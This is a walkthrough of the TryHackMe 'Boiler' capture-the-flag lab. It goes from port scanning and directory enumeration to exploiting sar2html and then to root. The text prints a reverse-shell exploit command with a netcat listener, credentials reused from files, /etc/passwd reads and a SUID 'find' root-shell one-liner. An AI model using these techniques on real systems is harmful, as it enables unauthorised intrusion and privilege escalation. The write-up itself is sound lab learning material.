
# TryHackMe — Boiler CTF
  
**Topics:** Web enumeration, exposed credentials, Linux privilege escalation

> **Spoiler warning:** This write-up includes room answers and flags.

Boiler took me from a Joomla installation to sar2html, through two users, and finally to root. Along the way: plaintext passwords, hidden files, and a sudo entry that was literally messing with me.

## 1. Initial enumeration

First, I ran a full TCP port scan:

```bash
sudo nmap -sS -Pn -sV -sC -O -p- -T5 10.112.190.74
```

Relevant results:

```text
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.3
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)

80/tcp    open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 1 disallowed entry
|_/
|_http-title: Apache2 Ubuntu Default Page: It works

10000/tcp open  http    MiniServ 1.930 (Webmin httpd)

55007/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
```

Four open ports. FTP allowed anonymous login, HTTP showed the default Apache page, Webmin was on port 10000, and SSH was hiding on **55007**.

That SSH port is why scanning all TCP ports with `-p-` mattered.

> **Question:** What is on the highest port?  
> **Answer:** `ssh`

> **Question:** What's running on port 10000?  
> **Answer:** `Webmin`

My notes do not include the FTP directory listing or the accepted answer to the Webmin exploitation question, so those two answers are not reproduced here.

> **IP address note:** My initial scan used `10.112.190.74`, while the later commands used `10.114.139.9`. The excerpts preserve the addresses from my notes.

## 2. Web enumeration — keep digging

During web enumeration, I found a Joomla installation at:

```text
http://10.114.139.9/joomla/
```

I noted its version as **Joomla 3.9**.

> **Question:** What CMS can you access?  
> **Answer:** `Joomla`

I then enumerated `/joomla` recursively with Feroxbuster.

The command below is reconstructed from the settings shown in my saved output:

```bash
feroxbuster \
  -u http://10.114.139.9/joomla \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt \
  -t 50 \
  -d 3 \
  --timeout 7 \
  --extract-links
```

Relevant results, without the entire wall of terminal output:

```text
301  /joomla/_database/
301  /joomla/_files/
301  /joomla/_archive/
301  /joomla/administrator/
301  /joomla/_test/

200  /joomla/_archive/index.html
200  /joomla/_files/index.html
200  /joomla/_database/index.html
200  /joomla/_test/index.php
```

The interesting discovery was:

```text
/joomla/_test/index.php
```

This page exposed **sar2html**. A file discovered during enumeration also disclosed the exact version:

```text
SAR2HTML 3.2.1
```

Joomla got my attention, but the useful lead was sitting inside `_test`.

> **Question:** Keep enumerating, you'll know when you find it.  
> **Finding:** `sar2html`

## 3. Initial access through sar2html

I used a sar2html exploit script against the discovered page: (https://github.com/HackerTyperAbuser/CVE-2025-34030-PoC)

Set up your listener first:

```bash

rlwrap nc -lvnp 4444
```

Then use the exploit:

```bash
python3 exploit.py \
  --url 'http://10.114.139.9/joomla/_test/index.php?plot=NEW' \
  --lhost 192.168.196.179 \
  --lport 4444
```

Relevant output:

```text
[*] Reverse shell handler set to: 192.168.196.179:4444
[*] Attempting connection to target...
[*] Target is alive attempting checks...
[+] Target is vulnerable to CVE-2025-34030!
[!] Attempting to exploit target...
[+] Exploit successful, check reverse shell.
```

> The CVE identifier above is what the script reported. My notes do not include the script's source or an independent verification of that mapping.

The resulting shell was running as `www-data`, inside the application directory:

```text
www-data@Vulnerable:/var/www/html/joomla/_test$
```

We were in.

## 4. From www-data to basterd

Inside the same directory, I found `log.txt`:

```bash
cat log.txt
```

One line stood out:

```text
Aug 20 11:16:35 parrot sshd[2451]: Accepted password for basterd from 10.1.1.1 port 49824 ssh2 #pass: superduperp@$$
```

A username and a plaintext password in a log. Very considerate.

> **Question:** The interesting filename in the folder?  
> **Answer:** `log.txt`

Before trying the credentials, I checked whether the account existed:

```bash
cat /etc/passwd | grep basterd
```

```text
basterd:x:1001:1001::/home/basterd:
```

He does indeed.

I then tried SSH, remembering the port from the initial scan:

```bash
ssh -p 55007 basterd@10.114.139.9
```

At the password prompt, I entered:

```text
superduperp@$$
```

The login worked. I confirmed my identity:

```bash
id
```

```text
uid=1001(basterd) gid=1001(basterd) groups=1001(basterd)
```

## 5. From basterd to stoner

In basterd's home directory, I listed the files:

```bash
ls -la
```

Relevant result:

```text
-rwxr-xr-x 1 stoner basterd 699 Aug 21 2019 backup.sh
```

A readable backup script owned by another user. Worth a look:

```bash
cat backup.sh
```

Relevant excerpt:

```bash
REMOTE=1.2.3.4

SOURCE=/home/stoner
TARGET=/usr/local/backup

LOG=/home/stoner/bck.log

DATE=`date +%y\.%m\.%d\.`

USER=stoner
#superduperp@$$no1knows

ssh $USER@$REMOTE mkdir $TARGET/$DATE
```

Okay wow. Another plaintext password in `backup.sh`. :)


> **Question:** Where was the other user's password stored?  
> **Answer:** `backup`  
> The question asks for the filename without its extension.

I tried the credentials over SSH:

```bash
ssh -p 55007 stoner@10.114.139.9
```

Using the password:

```text
superduperp@$$no1knows
```

And the rest is history:

```bash
id
```

```text
uid=1000(stoner) gid=1000(stoner) groups=1000(stoner),4(adm),24(cdrom),30(dip),46(plugdev),110(lxd),115(lpadmin),116(sambashare)
```

### Finding the user flag

I checked my location and listed all files:

```bash
pwd
ls -la
```

Relevant output:

```text
/home/stoner

drwx------ 2 stoner stoner 4096 Dec 15 16:27 .cache
drwxrwxr-x 2 stoner stoner 4096 Aug 22 2019 .nano
-rw-r--r-- 1 stoner stoner   34 Aug 21 2019 .secret
```

I read the hidden file:

```bash
cat .secret
```

```text
`[REDACTED]`
```


> **Question:** user.txt  
> **Flag:** `[REDACTED]`
> **Location:** `/home/stoner/.secret`

## 6. Privilege escalation — "NotThisTime"

First, I checked sudo permissions:

```bash
sudo -l
```

```text
User stoner may run the following commands on Vulnerable:
    (root) NOPASSWD: /NotThisTime/MessinWithYa
```

A passwordless command as root? Looking good.

I checked the path:

```bash
ls -la /NotThisTime/MessinWithYa
```

```text
ls: cannot access '/NotThisTime/MessinWithYa': No such file or directory
```

### SUID enumeration

I moved on to checking SUID binaries:

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```

Among the results was:

```text
260428 228 -r-sr-xr-x 1 root root 232196 Feb 8 2016 /usr/bin/find
```

`find` was owned by root and had the SUID bit set. Very suspicous. Looking online I found the followng command to give us a root shell:


```bash
find . -exec /bin/sh -p \;
```

Then checked the resulting shell:

```bash
id
```

```text
uid=1000(stoner) gid=1000(stoner) euid=0(root) groups=1000(stoner),4(adm),24(cdrom),30(dip),46(plugdev),110(lxd),115(lpadmin),116(sambashare)
```

The important part was:

```text
euid=0(root)
```

The real user ID still belonged to stoner, but the shell had root's effective privileges.

> **Question:** What did you exploit to get the privileged user?  
> **Answer:** `find`

## 7. Root flag

I entered root's home directory and listed its contents:

```bash
cd /root
ls
```

```text
root.txt
```

Then read the flag:

```bash
cat root.txt
```

```text
`[REDACTED]`
```

The machine had one last comment to make.

> **Question:** root.txt  
> **Flag:** `[REDACTED]`

Root achieved. :)
